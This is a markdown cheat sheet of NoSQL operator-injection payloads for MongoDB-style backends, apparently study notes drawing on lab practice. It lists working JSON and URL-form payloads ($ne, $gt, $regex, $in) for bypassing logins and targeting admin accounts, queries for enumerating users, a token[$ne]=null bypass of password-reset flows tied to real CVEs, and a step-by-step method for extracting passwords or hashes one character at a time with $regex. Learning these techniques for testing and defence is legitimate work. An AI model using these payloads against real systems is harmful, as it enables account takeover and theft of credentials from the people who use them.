# Operator injection (auth bypass, record selection, $regex extraction)

Distilled from notes 01, 05, 06, 07, 08, 09, 11, 15. Paraphrased. The "object where a string was expected" class - no quote-breaking needed.

## Authentication bypass
Login body `{"username":"wiener","password":"peter"}`:
```
{"username":{"$ne":null},"password":{"$ne":null}}     # first user (NoSQL ' OR 1=1--)
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
{"username":{"$gt":""},"password":{"$gt":""}}         # any non-empty value
{"username":{"$gt":undefined},"password":{"$gt":undefined}}
{"username":{"$regex":".*"},"password":{"$regex":".*"}}
{"username":{"$exists":true},"password":{"$exists":true}}
```
URL/bracket equivalents:
```
username[$ne]=toto&password[$ne]=toto
username[$regex]=.*&password[$regex]=.*
username[$exists]=true&password[$exists]=true
```
`$ne:null` / `$gt:""` match the first real document -> logged in as the first user.

## Target a specific account
```
{"username":{"$in":["admin","administrator","superadmin","root"]},"password":{"$ne":""}}
{"username":{"$regex":"admin.*"},"password":{"$ne":""}}
{"username":"admin","password":{"$ne":""}}            # known username, bypass password
```

## Reconnaissance
```
{"admin_flag":{"$exists":true}}                       # is a field present?
{"username":{"$nin":["admin","guest"]},"password":{"$ne":null}}   # next account after known ones
username[$ne]=admin&pass[$lt]=s                        # brute to discover more users
```

## Password-reset / token bypass (operator in a token field)
A reset flow that does `findOne({email, resetPasswordToken: token, ...})`:
```
{"email":"admin@example.com","token":{"$ne":null},"newPassword":"attacker"}
email=admin@example.com&token[$ne]=null&newPassword=attacker     # form-data
```
`$ne:null` matches any non-null token -> reset ANY account without the token (real: Aquila CMS CVE-2024-48573, where Mongoose `sanitizeFilter` wasn't applied to `findOne`; Rocket.Chat CVE-2021-22911 via `$regex`).

## Data extraction with $regex (no JS needed)
Test: `{"username":"admin","password":{"$regex":"^.*"}}` (matches) vs a wrong password (differs) = extractable.
- **First char:** `{"username":"admin","password":{"$regex":"^a"}}` ... `^b` ... across the alphabet+digits.
- **Build up:** `^a` -> `^ab` -> `^abc` per position.
- **Length:** `{"password":{"$regex":"^.{8}$"}}` true iff length 8.
- **URL form:** `username[$ne]=toto&password[$regex]=^a.*` ... iterate.
Automate: a loop appending each candidate char, watching the differential (content, size, status, or a 302 redirect) - see `blind-and-extraction.md`.

## Notes
- $regex extraction is slow but reliable and needs no server-side JS (works where `$where` is disabled).
- If the password is stored as a hash, `$regex` extracts the HASH; crack offline (Hashcat).
- Enumerate usernames first (`username[$regex]=^a.*` tree) then extract each password.
